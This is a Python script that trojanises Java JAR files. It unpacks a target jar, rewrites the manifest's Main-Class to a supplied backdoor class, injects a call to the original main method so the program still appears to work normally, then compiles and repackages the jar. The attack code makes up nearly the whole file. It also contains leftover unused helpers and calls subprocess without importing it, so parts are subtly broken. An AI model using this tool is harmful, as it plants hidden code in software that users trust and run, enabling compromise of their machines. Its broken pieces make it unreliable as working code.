import os
import tarfile
import tempfile
import gzip
from typing import Optional, Callable
from contextlib import contextmanager
import shlex
from subprocess import Popen, PIPE
import zipfile
import shutil

def make_tarfile(
    output_filename: str,
    source_dir: str,
    archive_name: str,
    custom_filter: Optional[Callable] = None,
) -> None:
    def _filter_timestamps(tar_info: "tarfile.TarInfo") -> Optional["tarfile.TarInfo"]:
        tar_info.mtime = 0
        return tar_info if custom_filter is None else custom_filter(tar_info)

    descriptor, unzipped_filename = tempfile.mkstemp()
    try:
        with tarfile.open(unzipped_filename, "w") as tar:
            tar.add(source_dir, arcname=archive_name, filter=_filter_timestamps)
        with gzip.GzipFile(
            filename="", fileobj=open(output_filename, "wb"), mode="wb", mtime=0
        ) as gzipped_tar, open(unzipped_filename, "rb") as tar_file:
            gzipped_tar.write(tar_file.read())
    finally:
        os.close(descriptor)
        os.remove(unzipped_filename)

@contextmanager
def run_interactive_shell_command(command, **kwargs):
    if isinstance(command, str):
        command = shlex.split(command)

    process = Popen(command,
                    stdout=PIPE,
                    stderr=PIPE,
                    stdin=PIPE,
                    universal_newlines=True,
                    **kwargs)
    try:
        yield process
    finally:
        process.stdout.close()
        process.stderr.close()
        process.stdin.close()
        process.wait()

def start(target: str, backdoor: str, outfile: str):
    print("[*] Starting backdoor process")
    print("[*] Decompressing target to tmp directory...")
    with zipfile.ZipFile(target, 'r') as zip:
        zip.extractall("tmp")
    print("[*] Target dumped to tmp directory")

    print("[*] Modifying manifest file...")
    oldmain = ""
    man = open("tmp/META-INF/MANIFEST.MF", "r").read()
    with open("tmp/META-INF/MANIFEST.MF", "w") as f:
        for l in man.split("\n"):
            if "Main-Class" in l:
                oldmain = l[12:]
                f.write("Main-Class: Backdoor\n")
            else:
                f.write("%s\n" % l)
    print("[*] Manifest file modified")

    print("[*] Modifying provided backdoor...")
    inmain = False
    level = 0
    bd = open(backdoor, "r").read()
    with open("tmp/%s" % backdoor, 'w') as f:
        for l in bd.split("\n"):
            if "main(" in l:
                inmain = True
                f.write(l)
            elif "}" in l and level < 2 and inmain:
                f.write("%s.main(args);}" % oldmain)
                inmain = False
            elif "}" in l and level > 1 and inmain:
                level -= 1
                f.write(l)
            elif "{" in l and inmain:
                level += 1
                f.write(l)
            else:
                f.write(l)
    print("[*] Provided backdoor successfully modified")

    print("[*] Compiling modified backdoor...")
    if subprocess.call(['javac', '-cp', 'tmp/', 'tmp/%s' % backdoor], shell=False) != 0:
        print("[!] Error compiling %s" % backdoor)
    print("[*] Compiled modified backdoor")

    if len(oldmain) < 1:
        print("[!] Main-Class manifest attribute not found")
    else:
        print("[*] Repackaging target jar file...")
        createZip("tmp", outfile)
        print("[*] Target jar successfully repackaged")
    shutil.rmtree('tmp/')

def createZip(directory: str, output_filename: str) -> None:
    with zipfile.ZipFile(output_filename, 'w', zipfile.ZIP_DEFLATED) as zipf:
        for root, dirs, files in os.walk(directory):
            for file in files:
                file_path = os.path.join(root, file)
                arcname = os.path.relpath(file_path, start=directory)
                zipf.write(file_path, arcname=arcname)

if __name__ == "__main__":
    # Example usage
    start("target.jar", "Backdoor.java", "modified_target.jar")
